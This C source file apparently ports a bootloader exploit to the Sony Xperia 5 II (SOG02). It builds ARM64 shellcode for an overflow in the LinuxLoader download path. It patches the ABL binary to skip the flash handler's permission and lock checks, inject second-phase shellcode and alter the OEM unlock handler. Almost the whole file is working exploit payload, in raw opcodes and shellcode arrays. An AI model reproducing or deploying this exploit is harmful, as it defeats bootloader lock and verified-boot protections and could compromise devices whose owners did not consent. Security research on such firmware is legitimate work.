// SPDX-License-Identifier: GPL-3.0-or-later
/*
 * target-q51.c - edo X_Boot_SM8250_LA1.0.1_Q_51 bootloader target specifics
 *
 * SOG02 (Xperia 5 II, pdx206) port based on static analysis of
 * LinuxLoader-q51.pe and the p118 exploit model.
 */

#define OPW(ptr, w) \
    OPCODE(ptr, (w) & 0xff, ((w) >> 8) & 0xff, \
               ((w) >> 16) & 0xff, ((w) >> 24) & 0xff)

static const int q51_offset = 0x80004;
static const int q51_size   = 0x105000;
static const int q51_unlocked_size = 0;

static const int64_t q51_test3_hitadj  = -0x97ffeebfLL + 0x36A70LL - 4LL;
static const int64_t q51_test3_baseadj = -(0x97ffeebfLL + 0x36A70LL);
static const int q51_stage1_cont = 0x369e8;
static const char q51_test4_cmd[] = "flash:fb";


static void q51_setup_test2(unsigned char *buff, int size, int offset)
{
    int i;

    for (i = (offset % 0x80); i < size; i += 0x80) {
        OPCODE(buff + i + 0x00, 0x01, 0x00, 0x00, 0x94);        // bl     #0x04
        OPCODE(buff + i + 0x04, 0xe2, 0xff, 0xff, 0x10);        // adr    x2, #-0x04
        OPCODE(buff + i + 0x08, 0xc2, 0x03, 0x02, 0xcb);        // sub    x2, lr, x2
        OPCODE(buff + i + 0x0c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x10, 0xfd, 0xff, 0xff, 0x97);        // bl     #-0x0c
        OPW(buff + i + 0x14, 0xd2f2ffe0);                       // movz   x0, #0x97ff, lsl #16
        OPW(buff + i + 0x18, 0xf29dd7e0);                       // movk   x0, #0xeebf
        OPCODE(buff + i + 0x1c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x20, 0xf9, 0xff, 0xff, 0x97);        // bl     #-0x1c
        OPCODE(buff + i + 0x24, 0xfe, 0xff, 0xff, 0xf0);        // adrp   lr, #-0x1000
        OPCODE(buff + i + 0x28, 0xc1, 0x47, 0x40, 0xb8);        // ldr    w1, [lr], #4
        OPCODE(buff + i + 0x2c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x30, 0xf5, 0xff, 0xff, 0x97);        // bl     #-0x2c
        OPCODE(buff + i + 0x34, 0x3f, 0x00, 0x00, 0x6b);        // cmp    w1, w0
        OPCODE(buff + i + 0x38, 0x81, 0xff, 0xff, 0x54);        // b.ne   #-0x10
        OPCODE(buff + i + 0x3c, 0x06, 0x00, 0x00, 0x14);        // b      #0x18

        OPCODE(buff + i + 0x40, 0xf1, 0xff, 0xff, 0x97);        // bl     #-0x3c
        snprintf(buff + i + 0x44, 5+7, "vxyz%06x-", i);

        OPCODE(buff + i + 0x50, 0xed, 0xff, 0xff, 0x97);        // bl     #-0x4c
        OPCODE(buff + i + 0x54, 0xa0, 0xff, 0xff, 0x10);        // adr    x0, #-0x0c
        OPCODE(buff + i + 0x58, 0x61, 0xff, 0xff, 0x10);        // adr    x1, #-0x14
        OPCODE(buff + i + 0x5c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x60, 0xe9, 0xff, 0xff, 0x97);        // bl     #-0x5c
        OPCODE(buff + i + 0x64, 0x42, 0xfc, 0x44, 0xd3);        // lsr    x2, x2, #4
        OPCODE(buff + i + 0x68, 0x21, 0x00, 0x02, 0x8b);        // add    x1, x1, x2
        OPCODE(buff + i + 0x6c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x70, 0xe5, 0xff, 0xff, 0x97);        // bl     #-0x6c
        OPW(buff + i + 0x74, 0xd2889b94);                       // movz   x20, #0x44dc
        OPCODE(buff + i + 0x78, 0xd4, 0x03, 0x14, 0xcb);        // sub    x20, lr, x20
        OPCODE(buff + i + 0x7c, 0x80, 0x02, 0x1f, 0xd6);        // br     x20
    }
}


static const uint32_t q51_strlen_stub[] = {
    0xaa0003e1, 0x39400022, 0x34000062, 0x91000421,
    0x17fffffd, 0xcb000020, 0xd65f03c0,
};

static void q51_setup_test3(unsigned char *buff, int size, int offset)
{
    int i, j;

    memset(buff, 0, size);
    if (offset < 0)
        offset = size - 0x4000;

    static const uint32_t block[] = {
        0x10000003, 0xb9406861, 0xcb010060, 0x529dd7e2,
        0x72b2ffe2, 0xb8404c61, 0x6b02003f, 0x54ffffc1,
        0xd29dd7e2, 0xf2b2ffe2, 0xf2ddd7e2, 0xf2f2ffe2,
        0xcb0303c1, 0x8b020021, 0xf8007001, 0x8b020064,
        0xf800f004, 0xd28d4e05, 0xf2a00065, 0xcb050064,
        0xd289f106, 0xf2a00166, 0x8b060085, 0xf90000a4,
        0xd61f0060,
    };

    int bs = 0x100;

    for (i = offset; i < size; i += bs) {
        snprintf(buff + (0x2000 + i / bs * 16), 8, "%06x:", i);
        for (j = 0; j < bs; j += 4)
            OPCODE(buff + i + j, 0xc0, 0x03, 0x5f, 0xd6);      // ret
        for (j = 0; j < (int)(sizeof(block) / sizeof(block[0])); j++)
            OPW(buff + i + 4 * j, block[j]);
        *(uint32_t *)(buff + i + 0x68) = i - (0x2000 + i / bs * 16);
    }

    int shift = offset & 0xfff;
    int ps = (0x3bc - shift) & 0xfff;
    for (i = offset; i < size; i += 0x1000) {
        int pos = i + ps;
        if (pos + (int)sizeof(q51_strlen_stub) <= size)
            for (j = 0; j < (int)(sizeof(q51_strlen_stub) / sizeof(q51_strlen_stub[0])); j++)
                OPW(buff + pos + 4 * j, q51_strlen_stub[j]);
    }
}


static const int q51_ll_offset = 0x100000;

/* First-phase overflow payload shared by test4/test5.
 *
 * load_pe() has placed the original LinuxLoader PE image at buff[0..].
 * Transfer byte i is written to (L - 0x100000 + i), so copy the original
 * low image bytes to buff[0x100000..0x104fff].  This preserves all stock
 * helpers (formatter, strlen, copy, ...); only RVA 0x4904 is patched.
 *
 * The handler at 0x4904:
 *  - checks the caller return address (0x369e8) and otherwise returns
 *  - computes base = LR - 0x369e8
 *  - saves the original download buffer ptr and writes base into
 *    [base+0xb4f88] (state+0x38)
 *  - stores (base + addend) and the saved buffer ptr at [x19] (U+9), giving
 *    the 4-byte marker consumed by the stock DATA response path
 *  - returns x0 = payloadsize to the stock handler so it sets state+0x18 and
 *    continues through the intact formatter/response code.
 */
static void q51_setup_firstphase(unsigned char *buff, int size, int payloadsize, uint32_t addend)
{
    int i;
    unsigned char orig[0x5000];
    static const uint32_t handler_tpl[] = {
        0x53002fcb, 0x52813d0c, 0x6b0c017f, 0x540001c1,
        0xd28d3d0b, 0xf2a0006b, 0xcb0b03ce, 0x9000058d,
        0x913e21ad, 0xf94001ac, 0xf90001ae, 0x00000000,
        0x00000000, 0x8b0f01cf, 0xa900326f, 0x18000060,
        0xd65f03c0, 0xd65f03c0, 0x00000000,
    };
    uint32_t handler[sizeof(handler_tpl) / sizeof(handler_tpl[0])];

    if (size < q51_ll_offset)
        return;

    int copylen = (int)sizeof(orig);
    if (q51_ll_offset + copylen > size)
        copylen = size - q51_ll_offset;

    memcpy(orig, buff, copylen);
    memset(buff, 0, q51_ll_offset);
    memcpy(buff + q51_ll_offset, orig, copylen);
    if (size > q51_ll_offset + copylen)
        memset(buff + q51_ll_offset + copylen, 0, size - q51_ll_offset - copylen);

    int pos = q51_ll_offset + 0x4904;
    if (pos + (int)sizeof(handler) > size)
        return;

    memcpy(handler, handler_tpl, sizeof(handler));
    handler[11] = 0x5280000f | ((addend & 0xffff) << 5);          // mov  w15, #lo
    handler[12] = 0x72a0000f | (((addend >> 16) & 0xffff) << 5);  // movk w15, #hi, lsl 16

    for (i = 0; i < (int)(sizeof(handler) / sizeof(handler[0])); i++)
        OPW(buff + pos + 4 * i, handler[i]);
    *(uint32_t *)(buff + pos + 0x48) = payloadsize;
}

static void q51_setup_test4(unsigned char *buff, int size, int offset, int payloadsize)
{
    (void)offset;
    q51_setup_firstphase(buff, size, payloadsize, 0x11111111);
}

static void q51_setup_test5(unsigned char *buff, int size, int offset, int payloadsize)
{
    (void)offset;
    q51_setup_firstphase(buff, size, payloadsize, 0x000369e8);
}


static void q51_patch_abl(unsigned char *ablcode, int extended)
{
    (void)extended;

    // Skip permission/lock checks in flash handler (0x3468c -> 0x346bc)
    OPW(ablcode + 0x3468c, 0x1400000c);                         // b #0x30

    // Unknown partition path at 0x34728 branches to second phase shellcode
    OPW(ablcode + 0x34728, 0x14019255);                         // b #0x64954 (0x9907c)

    // Second phase shellcode at .text hole 0x9907c
    static const uint32_t sc[] = {
        0xf0fffb20, 0xd2940001, 0xf2a00121, 0xd50b7e20,
        0x91001000, 0xeb01001f, 0x54ffffab, 0xd508751f,
        0xd5033fdf, 0xf840b265, 0xf00000c2, 0x913e4042,
        0xf9000045, 0xf0fffb23, 0xd1001a64, 0x9100c3e0,
        0x52800106, 0x531c7c67, 0x710024ff, 0x1100c0e8,
        0x11015ce9, 0x1a899107, 0x39000007, 0x91000400,
        0x531c6c63, 0x710004c6, 0x54fffee1, 0x528005e7,
        0x39000007, 0x91000400, 0x52800106, 0x531c7c87,
        0x710024ff, 0x1100c0e8, 0x11015ce9, 0x1a899107,
        0x39000007, 0x91000400, 0x531c6c84, 0x710004c6,
        0x54fffee1, 0x52800147, 0x39000007, 0x91000400,
        0x3900001f, 0x9100c3e0, 0x17fe6d47,
    };
    for (int k = 0; k < (int)(sizeof(sc) / sizeof(sc[0])); k++)
        OPW(ablcode + 0x9907c + 4 * k, sc[k]);

    // OEM unlock handler patch at 0x59128
    OPW(ablcode + 0x59128 + 0x00, 0x39400662);                  // ldrb  w2, [x19, #1]
    OPW(ablcode + 0x59128 + 0x04, 0x51016042);                  // sub   w2, w2, #0x58
    OPW(ablcode + 0x59128 + 0x08, 0x7100045f);                  // cmp   w2, #1
    OPW(ablcode + 0x59128 + 0x0c, 0x54000388);                  // b.hi  #0x70 (0x591a4)
    OPW(ablcode + 0x59128 + 0x10, 0x900002a1);                  // adrp  x1, #0xad000
    OPW(ablcode + 0x59128 + 0x14, 0x91140021);                  // add   x1, x1, #0x500
    OPW(ablcode + 0x59128 + 0x18, 0x39003422);                  // strb  w2, [x1, #0xd]
    OPW(ablcode + 0x59128 + 0x1c, 0x52813302);                  // mov   w2, #0x998
    OPW(ablcode + 0x59128 + 0x20, 0x52800020);                  // mov   w0, #1
    OPW(ablcode + 0x59128 + 0x24, 0x97ff16d9);                  // bl    0x1ecb0
    OPW(ablcode + 0x59128 + 0x28, 0x35fffe20);                  // cbnz  w0, #-0x3c (0x59114)
    OPW(ablcode + 0x59128 + 0x2c, 0x14000012);                  // b     #0x48 (0x5919c)

    // "Download Finished" cache clean/invalidate patch at 0x32e98
    OPW(ablcode + 0x32e98 + 0x00, 0xf9401ea0);                  // ldr   x0, [x21, #0x38]
    OPW(ablcode + 0x32e98 + 0x04, 0x8b080001);                  // add   x1, x0, x8
    OPW(ablcode + 0x32e98 + 0x08, 0xd50b7e20);                  // dc    civac, x0
    OPW(ablcode + 0x32e98 + 0x0c, 0x91001000);                  // add   x0, x0, #4
    OPW(ablcode + 0x32e98 + 0x10, 0xeb01001f);                  // cmp   x0, x1
    OPW(ablcode + 0x32e98 + 0x14, 0x54ffffab);                  // b.lt  #-0x0c
    OPW(ablcode + 0x32e98 + 0x18, 0xd5033f9f);                  // dsb   sy
    OPW(ablcode + 0x32e98 + 0x1c, 0xd508751f);                  // ic    iallu
    OPW(ablcode + 0x32e98 + 0x20, 0xd5033fdf);                  // isb
}

static const int q51_vb_size = 0xc000;

static void q51_test6_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}

static void q51_test7_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void q51_test8_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void q51_test9_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}
